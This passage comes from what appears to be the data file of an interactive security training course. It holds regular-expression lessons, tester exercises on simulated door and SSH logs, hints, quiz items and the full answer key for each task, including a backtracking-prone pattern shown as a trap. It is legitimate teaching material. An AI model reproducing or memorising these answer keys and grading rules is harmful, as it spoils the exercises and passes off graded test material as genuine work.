the character before it optional.",yes:["http://intranet","see https://intranet"],no:["ftp://intranet","httpx://intranet","http:/intranet"]},{id:"box",title:"10. An exact number",goal:"A container number has four capital letters and then seven digits. Match the **whole** line, no more and no less.",yes:["HLXU1002145","MSKU0000001"],no:["HLX1002145","HLXU100214","HLXU10021455","hlxu1002145","HLXU 1002145"]}]},checks:[{id:"word",title:"Exercise 1: plain text",detail:"The exercises are in the **Regex Tester**. Every line in the lists has to turn green.",type:"simulated_state",condition:"rx-word",see:{t:"Plain characters",id:"s-plain-characters"},near:[{k:"if",cond:"rx-p ~ /^word [a-z]/",html:"Capital letters matter: the lines say DENIED."},{k:"if",cond:"rx-p ~ /^word DEN[IY]?$/",html:"That is too short. It also finds DENY."}],hints:["Type the word that you want to find, exactly as it is written.","Six capital letters.","The pattern is <code>DENIED</code>."],learnHtml:"A pattern can be as simple as a word. It fits if the word stands anywhere in the line. Capital and small letters are different characters. Type into the field between the two slashes, and watch the lists.",answer:{steps:["The pattern is <code>DENIED</code>."]},titleHtml:"Exercise 1: plain text",detailHtml:"The exercises are in the <strong>Regex Tester</strong>. Every line in the lists has to turn green."},{id:"dot",title:"Exercise 2: any character",type:"simulated_state",condition:"rx-dot",see:{t:"One character",id:"s-one-character"},near:[{k:"if",cond:"rx-p ~ /^dot gate-\\*/",html:"In a regex, the star is not a joker. Use a dot for any character."},{k:"if",cond:"rx-p ~ /^dot gate-?$/",html:"Now it also finds a gate without a number. Something has to stand behind the hyphen."}],hints:["Write the part that is always the same. Then add the joker.","<code>gate-</code> and then one dot.","The pattern is <code>gate-.</code>"],learnHtml:"The dot is the joker: any one character, but exactly one. <code>gate-.</code> is happy with gate-1 and gate-9, and also with gate-x. If nothing stands behind the hyphen, it does not fit.",answer:{steps:["The pattern is <code>gate-.</code>"]},titleHtml:"Exercise 2: any character"},{id:"set",title:"Exercise 3: one of these",type:"simulated_state",condition:"rx-set",see:{t:"One character",id:"s-one-character"},near:[{k:"if",cond:"rx-p ~ /^set berth-\\.$/",html:"A dot also accepts 5, 9 and x. Allow only the digits 1 to 4, with brackets."},{k:"if",cond:"rx-p ~ /^set berth-1-4/",html:"The range needs square brackets around it: <code>[1-4]</code>."}],hints:["<code>berth-</code>, and then a bracket with the allowed digits.","A range is written with a hyphen: <code>[1-4]</code>.","The pattern is <code>berth-[1-4]</code>. <code>berth-[1234]</code> is the same."],learnHtml:"Square brackets offer a choice for <strong>one</strong> place. With a hyphen between two characters you give a range, so you do not have to write them all.",answer:{steps:["The pattern is <code>berth-[1-4]</code>.","<code>berth-[1234]</code> is the same."]},titleHtml:"Exercise 3: one of these"},{id:"neg",title:"Exercise 4: anything but",type:"simulated_state",condition:"rx-neg",see:{t:"One character",id:"s-one-character"},near:[{k:"if",cond:"rx-p ~ /^neg \\[0-9\\]/",html:"That finds the digits. Put <code>^</code> directly behind the opening bracket."},{k:"if",cond:"rx-p ~ /^neg \\^/",html:"In front of the bracket, <code>^</code> means the start of the line. It has to stand inside."},{k:"if",cond:"rx-p ~ /^neg \\[a-z/",html:"Letters are not the only dirt. There is also a space and a hyphen. Say what it should <strong>not</strong> be."}],hints:["Start with a bracket for digits, then turn it around.","<code>^</code> behind the opening bracket means not.","The pattern is <code>[^0-9]</code>."],learnHtml:"If <code>^</code> stands directly behind the opening bracket, it turns the choice around: any character except these. That is how you find dirt in data. <code>44l7</code> contains a small L, which is hard to see.",answer:{steps:["The pattern is <code>[^0-9]</code>."]},titleHtml:"Exercise 4: anything but"},{id:"esc",title:"Exercise 5: a real dot",type:"simulated_state",condition:"rx-esc",see:{t:"Plain characters",id:"s-plain-characters"},near:[{k:"if",cond:"rx-p ~ /^esc 10\\.20\\.4\\.17/",html:"Look at the red line: <code>4317</code>. Your dot matches the 3. Write <code>\\.</code> instead."},{k:"if",cond:"rx-p ~ /^esc 10\\\\\\.20\\.4/",html:"The first dot is right. The other ones need a backslash too."}],hints:["Write the address first. Which lines turn red, and why?","Put a backslash in front of each dot.","The pattern is <code>10\\.20\\.4\\.17</code>"],learnHtml:"This is the most common mistake with addresses: every dot matches any character, so you find more than you wanted. The backslash makes it a normal dot.",answer:{steps:["The pattern is <code>10\\.20\\.4\\.17</code>"]},titleHtml:"Exercise 5: a real dot"},{id:"start",title:"Exercise 6: at the start",type:"simulated_state",condition:"rx-start",see:{t:"Positions",id:"s-positions"},near:[{k:"if",cond:"rx-p ~ /^start ERROR$/",html:"That finds the word anywhere. Pin it to the start of the line with <code>^</code>."},{k:"if",cond:"rx-p ~ /^start ERROR\\^/",html:"The <code>^</code> belongs in front of the word."}],hints:["You need the sign for the start of the line, and then the word.","The sign is <code>^</code>.","The pattern is <code>^ERROR</code>"],learnHtml:"<code>^</code> does not match a character. It says where the match has to be: at the very start of the line. That is the way to find entries of one kind, without the lines that only mention the word.",answer:{steps:["The pattern is <code>^ERROR</code>"]},titleHtml:"Exercise 6: at the start"},{id:"end",title:"Exercise 7: at the end",type:"simulated_state",condition:"rx-end",see:{t:"Positions",id:"s-positions"},near:[{k:"if",cond:"rx-p ~ /^end \\.exe/",html:"Your dot matches any character, also the hyphen in about-exe. Write <code>\\.</code>"},{k:"if",cond:"rx-p ~ /^end \\\\\\.exe$/",html:"Now setup.exe.txt is found too. Pin the pattern to the end with <code>$</code>."},{k:"if",cond:"rx-p ~ /^end exe/",html:"The dot is missing: myexe is not a program."}],hints:["First a real dot, then the letters, then the sign for the end.","A real dot is <code>\\.</code>, and the end of the line is <code>$</code>.","The pattern is <code>\\.exe$</code>"],learnHtml:"<code>$</code> is the partner of <code>^</code>: the end of the line. <code>invoice.pdf.exe</code> is a classic trick. People see .pdf, but Windows looks at the end.",answer:{steps:["The pattern is <code>\\.exe$</code>"]},titleHtml:"Exercise 7: at the end"},{id:"plus",title:"Exercise 8: one or more",type:"simulated_state",condition:"rx-plus",see:{t:"How often",id:"s-how-often"},near:[{k:"if",cond:"rx-p ~ /^plus badge=\\[0-9\\]\\*/",html:"<code>*</code> accepts zero digits, so the empty badge fits. You need at least one: <code>+</code>."},{k:"if",cond:"rx-p ~ /^plus badge=\\.\\+/",html:"This also accepts the word none. Allow only digits."},{k:"if",cond:"rx-p ~ /^plus badge=.*\\\\d/",html:"<code>\\d</code> works only with grep -P. Here, use <code>[0-9]</code>."}],hints:["<code>badge=</code>, one digit, and the sign for one or more.","One digit is <code>[0-9]</code>.","The pattern is <code>badge=[0-9]+</code>"],learnHtml:"You do not know how many digits will come. <code>+</code> repeats the piece directly before it, one or more times. With <code>*</code> instead, an empty badge would be fine too.",answer:{steps:["The pattern is <code>badge=[0-9]+</code>"]},titleHtml:"Exercise 8: one or more"},{id:"opt",title:"Exercise 9: maybe",type:"simulated_state",condition:"rx-opt",see:{t:"How often",id:"s-how-often"},near:[{k:"if",cond:"rx-p ~ /^opt http$/",html:"That also finds httpx. Go on until the two slashes."},{k:"if",cond:"rx-p ~ /^opt http\\./",html:"A dot also accepts the x. Make the s optional: <code>s?</code>"},{k:"if",cond:"rx-p ~ /^opt https:/",html:"Now http without s is missing. Which sign makes a character optional?"}],hints:["Write the longer address. Then make one letter optional.","The <code>?</code> stands directly behind the <code>s</code>.","The pattern is <code>https?://</code>"],learnHtml:"<code>?</code> means: this piece may be missing. It belongs only to the one character before it. So <code>https?</code> is http or https, but never httpx.",answer:{steps:["The pattern is <code>https?://</code>"]},titleHtml:"Exercise 9: maybe"},{id:"box",title:"Exercise 10: an exact number",type:"simulated_state",condition:"rx-box",see:{t:"The whole line or a part",id:"s-the-whole-line-or-a-part"},near:[{k:"if",cond:"rx-p ~ /^box \\[A-Z\\]\\{4\\}\\[0-9\\]\\{7\\}$/",html:"Nearly. HLXU10021455 has a match inside of it. Pin the start and the end."},{k:"if",cond:"rx-p ~ /^box \\^?\\[A-Z\\]\\+/",html:"<code>+</code> accepts any number of letters. Say exactly four: <code>{4}</code>."}],hints:["Four times a capital letter, then seven times a digit.","<code>[A-Z]{4}</code> are four capital letters. <code>[0-9]{7}</code> are seven digits. What about the ends?","The pattern is <code>^[A-Z]{4}[0-9]{7}$</code>"],learnHtml:"Curly brackets give an exact number. But a longer number contains a shorter one, so you also have to pin both ends of the line. This is how you check an input: everything, or nothing.",answer:{steps:["The pattern is <code>^[A-Z]{4}[0-9]{7}$</code>"]},titleHtml:"Exercise 10: an exact number"},{id:"visit",title:"Now in the terminal. The badges of visitors begin with 7. How many lines of `~/door.log` belong to visitors?",detail:"`grep -cE 'pattern' door.log` counts the lines that match.",type:"answer_submitted",prompt:"Number of lines",accept:["98"],see:{t:"In the terminal",id:"s-in-the-terminal"},near:[{k:"cmd",re:"grep .*-c?E? *'?7",fl:"",html:"That counts every line with a 7 in it, also in the time. Put <code>badge=</code> in front."},{k:"cmd",re:"^grep (?!.*-\\w*c)",fl:"",html:"Do not count by eye. Add <code>-c</code>."}],hints:["What stands directly before the badge number? Use that, so that a 7 in the time does not count.","<code>badge=7</code>, and then more digits.","<code>grep -cE &#39;badge=7[0-9]+&#39; door.log</code> prints <strong>98</strong>."],learnHtml:"Now the same in the terminal. <code>-c</code> counts matching lines, <code>-E</code> switches to the patterns that you have learned. Look at one line first with <code>head -3 door.log</code>, so that you know what stands around the number.",answer:{v:"98"},titleHtml:"Now in the terminal. The badges of visitors begin with 7. How many lines of <code>~/door.log</code> belong to visitors?",detailHtml:"<code>grep -cE &#39;pattern&#39; door.log</code> counts the lines that match."},{id:"early",title:"How many events happened between 06:00 and 06:29, on any day?",type:"answer_submitted",prompt:"Number of lines",accept:["22"],see:{t:"In the terminal",id:"s-in-the-terminal"},near:[{k:"cmd",re:"06:(?!\\[0-2\\])",fl:"",html:"That is the whole hour, or not quite the right minutes. The first digit of the minute may be 0, 1 or 2: <code>[0-2]</code>."},{k:"cmd",re:"'06:",fl:"",html:"Without the space in front, 06 could also be the minute, as in 17:06:12."}],hints:["Which digits can the first place of the minute have?","<code> 06:[0-2]</code> is a space, the hour, a colon, and the first digit of the minute.","<code>grep -cE &#39; 06:[0-2][0-9]:&#39; door.log</code> prints <strong>22</strong>."],learnHtml:"The minutes 00 to 29 begin with 0, 1 or 2. So you describe the first digit of the minute, and allow any digit for the second one. The space in front makes sure that you look at the hour.",answer:{v:"22"},titleHtml:"How many events happened between 06:00 and 06:29, on any day?"},{id:"who",title:"Somebody was refused at the server room several times on 16 November, in the minute 17:32. Which badge?",type:"answer_submitted",prompt:"Badge number",accept:["4431","badge=4431","badge 4431"],see:{t:"In the terminal",id:"s-in-the-terminal"},near:[{k:"ans",v:"Martin",html:"That is the name. The question asks for the number of the badge."},{k:"cmd",re:"server-room.*17:32",fl:"",html:"The order matters. In the log, the time stands before the door."}],hints:["Describe three things in the right order: the time, the door, the result.","<code>11-16 17:32:</code>, then <code>.*</code>, then <code>server-room</code>, and so on.","<code>grep -E &#39;11-16 17:32:.*server-room.*DENIED&#39; door.log</code> shows three lines with the badge <strong>4431</strong>."],learnHtml:"Three refusals within seconds, and then it worked. Such a burst is always worth a question. With <code>.*</code> you jump over everything between the parts that interest you.",answer:{v:"4431"},titleHtml:"Somebody was refused at the server room several times on 16 November, in the minute 17:32. Which badge?"}],flags:[],quiz:[{id:"q1",prompt:"What does `gate-.` match?",options:["Only the text gate-.","gate- and any number of characters","gate- at the end of a line","gate- and any one character"],correct:3,explanation:"A dot stands for exactly one character, whichever it is. It does not match if nothing stands there.",promptHtml:"What does <code>gate-.</code> match?",optionsHtml:["Only the text gate-.","gate- and any number of characters","gate- at the end of a line","gate- and any one character"],explHtml:"A dot stands for exactly one character, whichever it is. It does not match if nothing stands there."},{id:"q2",prompt:"`[^0-9]` means",options:["A digit at the very start of the line","A digit or nothing","A line without any characters in it","One character that is not a digit"],correct:3,explanation:"Directly behind `[`, the `^` means not. Outside of the brackets it means the start of the line.",promptHtml:"<code>[^0-9]</code> means",optionsHtml:["A digit at the very start of the line","A digit or nothing","A line without any characters in it","One character that is not a digit"],explHtml:"Directly behind <code>[</code>, the <code>^</code> means not. Outside of the brackets it means the start of the line."},{id:"q3",prompt:"Which pattern finds only lines that consist of digits from start to end?",options:["`^[0-9][0-9]*`","`^[0-9]+$`","`[0-9]*[0-9]`","`([0-9]+)`"],correct:1,explanation:"Without `^` and `$`, one digit anywhere in the line is enough for a match.",promptHtml:"Which pattern finds only lines that consist of digits from start to end?",optionsHtml:["<code>^[0-9][0-9]*</code>","<code>^[0-9]+$</code>","<code>[0-9]*[0-9]</code>","<code>([0-9]+)</code>"],explHtml:"Without <code>^</code> and <code>$</code>, one digit anywhere in the line is enough for a match."},{id:"q4",prompt:"Why does `10.20.4.1` also find `10.20.4.17` and `10x20x4x1`?",options:["grep rounds long numbers","Digits have a special meaning in every pattern","The dots match any character, and the end is open","grep ignores upper and lower case in addresses"],correct:2,explanation:"Write `\\.` for a real dot, and say what may stand behind the number. The next lab shows how.",promptHtml:"Why does <code>10.20.4.1</code> also find <code>10.20.4.17</code> and <code>10x20x4x1</code>?",optionsHtml:["grep rounds long numbers","Digits have a special meaning in every pattern","The dots match any character, and the end is open","grep ignores upper and lower case in addresses"],explHtml:"Write <code>\\.</code> for a real dot, and say what may stand behind the number. The next lab shows how."},{id:"q5",prompt:"What is the difference between `*` and `+`?",options:["`*` means any character, `+` means any digit","`+` is the faster one of the two","`*` also accepts zero times","None, they mean the same"],correct:2,explanation:"`badge=[0-9]*` matches an empty badge too. In file names on the command line, `*` has yet another meaning.",promptHtml:"What is the difference between <code>*</code> and <code>+</code>?",optionsHtml:["<code>*</code> means any character, <code>+</code> means any digit","<code>+</code> is the faster one of the two","<code>*</code> also accepts zero times","None, they mean the same"],explHtml:"<code>badge=[0-9]*</code> matches an empty badge too. In file names on the command line, <code>*</code> has yet another meaning."}],groups:[{title:"One character at a time",checks:["word","dot","set","neg","esc"]},{title:"Places and numbers",checks:["start","end","plus","opt","box"]},{title:"On a real log",checks:["visit","early","who"]}],walk:`<ol>
<li><code>DENIED</code></li>
<li><code>gate-.</code></li>
<li><code>berth-[1-4]</code></li>
<li><code>[^0-9]</code></li>
<li><code>10\\.20\\.4\\.17</code></li>
<li><code>^ERROR</code></li>
<li><code>\\.exe$</code></li>
<li><code>badge=[0-9]+</code></li>
<li><code>https?://</code></li>
<li><code>^[A-Z]{4}[0-9]{7}$</code></li>
<li><code>grep -cE &#39;badge=7[0-9]+&#39; door.log</code></li>
<li><code>grep -cE &#39; 06:[0-2][0-9]:&#39; door.log</code></li>
<li><code>grep -E &#39;11-16 17:32:.*server-room.*DENIED&#39; door.log</code></li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>What a regular expression is, and how to read one</li>
<li>How to match any character, one of several, or a position</li>
<li>How to say &quot;one or more&quot;, &quot;maybe&quot; and &quot;exactly four&quot;</li>
<li>How to use the pattern with <code>grep</code></li>
</ul>
<h2 id="s-a-description-instead-of-a-word">A description instead of a word</h2>
<p>A normal search finds a word. A <strong>regular expression</strong>, or regex, finds everything that fits a description: &quot;the word badge, an equals sign, and then some digits&quot;. Nearly every tool knows them: grep, sed, awk, jq, editors, programming languages, firewalls and the search of your log platform.</p>
<p>You read a pattern from left to right, one piece at a time. The Regex Tester on the desktop reads it aloud for you.</p>
<h2 id="s-plain-characters">Plain characters</h2>
<p>Letters and digits stand for themselves. <code>DENIED</code> finds DENIED, anywhere in the line. Upper and lower case are different, unless you ask grep to ignore that with <code>-i</code>.</p>
<p>These characters have a special meaning: <code>. * + ? ^ $ | ( ) [ ] { } \\</code></p>
<p>If you want one of them as itself, put a backslash in front. This is called <strong>escaping</strong>: <code>\\.</code> is a real dot, <code>\\$</code> a real dollar.</p>
<h2 id="s-one-character">One character</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Pattern</th>
<th>Matches</th>
</tr>
</thead>
<tbody><tr>
<td><code>.</code></td>
<td>Any one character</td>
</tr>
<tr>
<td><code>[123]</code></td>
<td>1, 2 or 3</td>
</tr>
<tr>
<td><code>[1-4]</code></td>
<td>One character from 1 to 4</td>
</tr>
<tr>
<td><code>[a-zA-Z]</code></td>
<td>One letter</td>
</tr>
<tr>
<td><code>[0-9a-f]</code></td>
<td>One digit or a letter from a to f</td>
</tr>
<tr>
<td><code>[^0-9]</code></td>
<td>One character that is <strong>not</strong> a digit</td>
</tr>
<tr>
<td><code>[.]</code></td>
<td>A real dot. Inside of brackets, most characters lose their power</td>
</tr>
</tbody></table></div>
<p>A bracket stands for exactly <strong>one</strong> character, however much you write into it. <code>[1-10]</code> does not mean one to ten: it means &quot;1 to 1, or 0&quot;.</p>
<p>There are also names for groups of characters, such as <code>[[:digit:]]</code>, <code>[[:alpha:]]</code> and <code>[[:space:]]</code>. The double brackets are needed.</p>
<h2 id="s-positions">Positions</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Pattern</th>
<th>Matches</th>
</tr>
</thead>
<tbody><tr>
<td><code>^</code></td>
<td>The start of the line</td>
</tr>
<tr>
<td><code>$</code></td>
<td>The end of the line</td>
</tr>
</tbody></table></div>
<p>These two do not match a character, but a place. <code>^ERROR</code> finds lines that begin with ERROR. <code>\\.exe$</code> finds names that end with .exe, so <code>invoice.pdf.exe</code> is found, and <code>setup.exe.txt</code> is not. <code>^$</code> finds empty lines.</p>
<p>The same <code>^</code> has two meanings: at the start of a pattern it is a position, behind <code>[</code> it means &quot;not&quot;.</p>
<h2 id="s-how-often">How often</h2>
<p>A <strong>quantifier</strong> says how often the piece directly before it may appear.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Pattern</th>
<th>How often</th>
</tr>
</thead>
<tbody><tr>
<td><code>*</code></td>
<td>Zero or more times</td>
</tr>
<tr>
<td><code>+</code></td>
<td>One or more times</td>
</tr>
<tr>
<td><code>?</code></td>
<td>Zero or one time</td>
</tr>
<tr>
<td><code>{4}</code></td>
<td>Exactly 4 times</td>
</tr>
<tr>
<td><code>{2,4}</code></td>
<td>2 to 4 times</td>
</tr>
<tr>
<td><code>{2,}</code></td>
<td>At least 2 times</td>
</tr>
</tbody></table></div>
<p><code>https?</code> means: http, and maybe an s. The <code>?</code> belongs only to the <code>s</code>. <code>[0-9]+</code> means: a digit, one or more times. <code>.*</code> means: anything, also nothing. You will use it to jump over things that you do not care about.</p>
<p>Careful: on the command line, <code>*.txt</code> is not a regular expression. There, the star itself means &quot;any characters&quot;. In a regex, the star needs something before it.</p>
<h2 id="s-the-whole-line-or-a-part">The whole line or a part</h2>
<p>A pattern matches if it fits <strong>somewhere</strong> in the line. <code>[A-Z]{4}[0-9]{7}</code> also finds a line with twelve digits, because seven of them are enough. If nothing else may stand there, pin both ends: <code>^[A-Z]{4}[0-9]{7}$</code>.</p>
<p>When you write a pattern, test it with lines that should match, and also with lines that should not. The second list finds the mistakes.</p>
<h2 id="s-in-the-terminal">In the terminal</h2>
<pre><code>grep -E  &#39;pattern&#39; file        lines that match
grep -cE &#39;pattern&#39; file        only count them
grep -oE &#39;pattern&#39; file        only the part that matched
grep -vE &#39;pattern&#39; file        lines that do not match
</code></pre>
<p><code>-E</code> stands for <strong>extended</strong> patterns. Without it, grep uses an older form in which <code>+ ? { } ( ) |</code> need a backslash. Use <code>-E</code>, and you can forget that.</p>
<p>Always put the pattern in single quotes. Otherwise the shell changes characters such as <code>*</code>, <code>$</code> and the space before grep sees them.</p>
<p>To describe a line of a log, copy one line and replace the parts that change:</p>
<pre><code>2026-11-16 17:32:44 door=server-room badge=4431 name=&quot;Martin Olson&quot; result=DENIED
            17:32:.*door=server-room.*DENIED$
</code></pre>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://www.gnu.org/software/grep/manual/html_node/Regular-Expressions.html" target="_blank" rel="noopener noreferrer">GNU grep manual: regular expressions</a></li>
<li><a href="https://man7.org/linux/man-pages/man7/regex.7.html" target="_blank" rel="noopener noreferrer">regex(7), the manual page on Linux</a></li>
</ul>
`,module:"27-text"},{schema_version:1,id:"03-regex-groups",title:"Groups, choices and traps",summary:"Patterns for real data. Match addresses and times properly, take only the part that you need, and meet a pattern that never comes back.",track:"core",difficulty:"intermediate",estimated_minutes:55,tags:["regex","grep","pcre","redos"],objectives:["Use groups and alternatives","Match numbers in a range","Avoid greedy matches","Look ahead and behind with grep -P","Recognise patterns that can hang a program"],standards:{cwe:["CWE-1333","CWE-185","CWE-777"],nist:["SP 800-92"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["text"],data:["auth"],apps:["tester","terminal","files","guide"],open:["tester"],banner:!1,notify:{title:"From: Paige",body:"Good patterns yesterday. The gateway log is harder: ~/auth.log. Ten more exercises first, then the real thing.",icon:"report"},regexText:`Nov 18 02:14:02 gw01 sshd[41200]: Failed password for martin from 198.51.100.201 port 50100 ssh2
Nov 18 02:14:04 gw01 sshd[41201]: Failed password for invalid user admin from 203.0.113.77 port 50107 ssh2
`,regex:[{id:"alt",title:"1. This or that",goal:"Find the lines with the level `ERROR` or `CRIT`. The sign `|` means or.",yes:["09:14 ERROR disk full","09:15 CRIT no power"],no:["09:16 INFO all fine","09:17 WARN 81 percent"]},{id:"grp",title:"2. Brackets around the choice",goal:"Find lines that **begin** with `ERROR` or `WARN`. Without a group, `^` belongs only to the first word.",yes:["ERROR disk full","WARN 81 percent"],no:["INFO no WARN today","last ERROR was fixed"]},{id:"ip",title:"3. Repeat a group",goal:"Match anything that is built like an IPv4 address: four numbers of 1 to 3 digits, with dots between them. Use a group and `{3}`.",yes:[{t:"from 203.0.113.77 port 22",m:"203.0.113.77"},{t:"10.20.4.17",m:"10.20.4.17"}],no:["version 24.04.1","10.20.4","1,000,000,000"]},{id:"edge",title:"4. The edge of a word",goal:"Find the user `root`, but not words that only contain it. `\\b` is the edge of a word.",yes:["for root from","user=root"],no:["for rootkit from","/usr/sbin/chroot","roots"]},{id:"time",title:"5. Numbers in a range",goal:"Accept only times that exist, from `00:00` to `23:59`, and nothing else on the line. Think about the hour in two parts.",yes:["00:00","09:14","19:59","23:59"],no:["24:00","29:10","9:14","12:60","12:345"]},{id:"twice",title:"6. The same again",goal:"Find a word that stands twice in a row, like `the the`. `\\1` means: the same text as group 1.",yes:["it is in the the log","restart restart nginx"],no:["the log of the server","it is in the log"]},{id:"lazy",title:"7. Not too much",goal:"Match only the first value with its quotes. `.*` takes as much as it can, so say which characters may stand between the quotes. Begin with `name=`.",yes:[{t:'name="Lily Bright" door="gate-1"',m:'name="Lily Bright"'},{t:'x name="Tom Hale" y="z"',m:'name="Tom Hale"'}],no:['door="gate-1"']},{id:"keep",title:"8. Only the value",flavour:"pcre",goal:"Match the user name, but **not** the text `user=` in front of it. In Perl patterns, `\\K` forgets everything before it.",yes:[{t:"ip=10.20.4.17 user=mary action=login",m:"mary"},{t:"user=paige",m:"paige"}],no:["ip=10.20.4.17","superuser"]},{id:"not",title:"9. Not followed by",flavour:"pcre",goal:"Find failed passwords for accounts that exist. `(?!...)` means: this must not come next.",yes:["Failed password for root from 203.0.113.77","Failed password for martin from 198.51.100.201"],no:["Failed password for invalid user admin from 203.0.113.77","Accepted password for martin from 10.20.4.66"]},{id:"bomb",title:"10. The pattern that never ends",flavour:"pcre",goal:"Somebody wanted lines that hold only small `a`s, and wrote `^(a+)+$`. Type that first and watch the message. Then write a simpler pattern that finds the same.",yes:["aaaa","aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"],no:["aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa!","aab",""]}]},checks:[{id:"alt",title:"Exercise 1: this or that",detail:"In the **Regex Tester**.",type:"simulated_state",condition:"rx-alt",see:{t:"Choices and groups",id:"s-choices-and-groups"},near:[{k:"if",cond:"rx-p ~ /^alt .* \\| /",html:"The spaces around <code>|</code> belong to the pattern now. Leave them out."},{k:"if",cond:"rx-p ~ /^alt \\[/",html:"Square brackets choose one character. For whole words, use <code>|</code>."}],hints:["Write both words, with the sign for &quot;or&quot; between them.","No spaces around the <code>|</code>. A space is a character too.","The pattern is <code>ERROR|CRIT</code>"],learnHtml:"Logs often have several words for the same thing. <code>|</code> gives a choice between whole words. You could also call grep twice, but then you would lose the order of the lines.",answer:{steps:["The pattern is <code>ERROR|CRIT</code>"]},titleHtml:"Exercise 1: this or that",detailHtml:"In the <strong>Regex Tester</strong>."},{id:"grp",title:"Exercise 2: brackets around the choice",type:"simulated_state",condition:"rx-grp",see:{t:"Choices and groups",id:"s-choices-and-groups"},near:[{k:"if",cond:"rx-p ~ /^grp \\^ERROR\\|WARN$/",html:"Look at the line that turned red. WARN is found anywhere. Put both words in round brackets."},{k:"if",cond:"rx-p ~ /^grp \\^ERROR\\|\\^WARN$/",html:"Right as well! That is the long way to write it."}],hints:["Try <code>^ERROR|WARN</code> and look at the red line. Then add brackets.","First <code>^</code>, then a group with both words.","The pattern is <code>^(ERROR|WARN)</code>"],learnHtml:"The <code>|</code> divides everything to its left from everything to its right. That is why the <code>^</code> works only for the first word. Round brackets keep the choice together, and the <code>^</code> stands in front of it.",answer:{steps:["The pattern is <code>^(ERROR|WARN)</code>"]},titleHtml:"Exercise 2: brackets around the choice"},{id:"ip",title:"Exercise 3: repeat a group",type:"simulated_state",condition:"rx-ip",see:{t:"An address in a pattern",id:"s-an-address-in-a-pattern"},near:[{k:"if",cond:"rx-p ~ /^ip .*[^\\\\]\\.\\)/",html:"Your dot matches any character, so a comma is fine too. Write <code>\\.</code>"},{k:"if",cond:"rx-p ~ /^ip .*\\{4\\}/",html:"Four times &quot;number and dot&quot; would need a dot at the end. Three times, and then a last number."}],hints:["One number of 1 to 3 digits is <code>[0-9]{1,3}</code>.","Number and dot go into a group, and the group gets <code>{3}</code>. Then comes the last number.","The pattern is <code>([0-9]{1,3}\\.){3}[0-9]{1,3}</code>"],learnHtml:"An address is three times the same thing, &quot;number and dot&quot;, and then a number. Instead of writing it four times, you repeat a group. Remember that the dot needs a backslash.",answer:{steps:["The pattern is <code>([0-9]{1,3}\\.){3}[0-9]{1,3}</code>"]},titleHtml:"Exercise 3: repeat a group"},{id:"edge",title:"Exercise 4: the edge of a word",type:"simulated_state",condition:"rx-edge",see:{t:"The edge of a word",id:"s-the-edge-of-a-word"},near:[{k:"if",cond:"rx-p ~ /^edge \\\\broot$/",html:"The start is right. Now rootkit is still found, because the end is open."},{k:"if",cond:"rx-p ~ /^edge  ?root $/",html:"With spaces you miss <code>user=root</code> at the end of a line. Use <code>\\b</code> on both sides."}],hints:["You need the edge twice: before the word and behind it.","The edge is <code>\\b</code>.","The pattern is <code>\\broot\\b</code>"],learnHtml:"Without edges, <code>root</code> is also found inside of chroot and rootkit. <code>\\b</code> matches no character. It is only the place where a word begins or ends.",answer:{steps:["The pattern is <code>\\broot\\b</code>"]},titleHtml:"Exercise 4: the edge of a word"},{id:"time",title:"Exercise 5: numbers in a range",type:"simulated_state",condition:"rx-time",see:{t:"Numbers in a range",id:"s-numbers-in-a-range"},near:[{k:"if",cond:"rx-p ~ /^time \\^?\\[0-2\\]\\[0-9\\]/",html:"That also accepts 24 to 29. Split the hour into two cases."},{k:"if",cond:"rx-p ~ /^time [^^]/",html:"The line may hold nothing else. Begin with <code>^</code> and end with <code>$</code>."},{k:"if",cond:"rx-p ~ /^time \\^\\[01\\]/",html:"The choice needs round brackets, otherwise <code>|</code> splits the whole pattern."}],hints:["The hour is a choice between two cases. Put it in round brackets.","<code>[01][0-9]</code> are the hours 00 to 19. <code>2[0-3]</code> are 20 to 23. The minutes are <code>[0-5][0-9]</code>.","The pattern is <code>^([01][0-9]|2[0-3]):[0-5][0-9]$</code>"],learnHtml:"A pattern does not know that 24 is too big. So you split the hour: it begins with 0 or 1 and then has any digit, or it begins with 2 and then has 0 to 3. The minutes are easier.",answer:{steps:["The pattern is <code>^([01][0-9]|2[0-3]):[0-5][0-9]$</code>"]},titleHtml:"Exercise 5: numbers in a range"},{id:"twice",title:"Exercise 6: the same again",type:"simulated_state",condition:"rx-twice",see:{t:"Choices and groups",id:"s-choices-and-groups"},near:[{k:"if",cond:"rx-p ~ /^twice \\[a-z\\]\\+ \\[a-z\\]\\+/",html:"Two words, but any two. <code>\\1</code> asks for the <strong>same</strong> word again."},{k:"if",cond:"rx-p ~ /^twice [^(]*\\\\1/",html:"<code>\\1</code> needs a group that it can point to. Put the first word in round brackets."}],hints:["One word of small letters is <code>[a-z]+</code>. Put it in a group.","Then a space, and then the same text again: <code>\\1</code>.","The pattern is <code>([a-z]+) \\1</code>"],learnHtml:"<code>\\1</code> is a memory: it stands for the text that the first group has just found. You do not know which word it will be, only that it comes twice. The same idea finds repeated characters in passwords.",answer:{steps:["The pattern is <code>([a-z]+) \\1</code>"]},titleHtml:"Exercise 6: the same again"},{id:"lazy",title:"Exercise 7: not too much",type:"simulated_state",condition:"rx-lazy",see:{t:"Greedy",id:"s-greedy"},near:[{k:"if",cond:'rx-p ~ /^lazy name="\\.\\*"$/',html:"Too greedy: it runs to the last quote. Replace the dot with <code>[^&quot;]</code>."},{k:"if",cond:'rx-p ~ /^lazy name="\\.\\*\\?"/',html:"Right idea, but <code>*?</code> exists only in <code>grep -P</code>. In every tool you can write <code>[^&quot;]*</code>."},{k:"if",cond:'rx-p ~ /^lazy "/',html:"Begin with <code>name=</code>, otherwise you find every value in quotes."}],hints:["Try <code>name=&quot;.*&quot;</code> first, and see how far the match goes.","A character that is not a quote is <code>[^&quot;]</code>.","The pattern is <code>name=&quot;[^&quot;]*&quot;</code>"],learnHtml:"Quantifiers are greedy. <code>&quot;.*&quot;</code> runs to the last quote in the line, and you get two values in one. Say what may stand between the quotes: anything except a quote.",answer:{steps:["The pattern is <code>name=&quot;[^&quot;]*&quot;</code>"]},titleHtml:"Exercise 7: not too much"},{id:"keep",title:"Exercise 8: only the 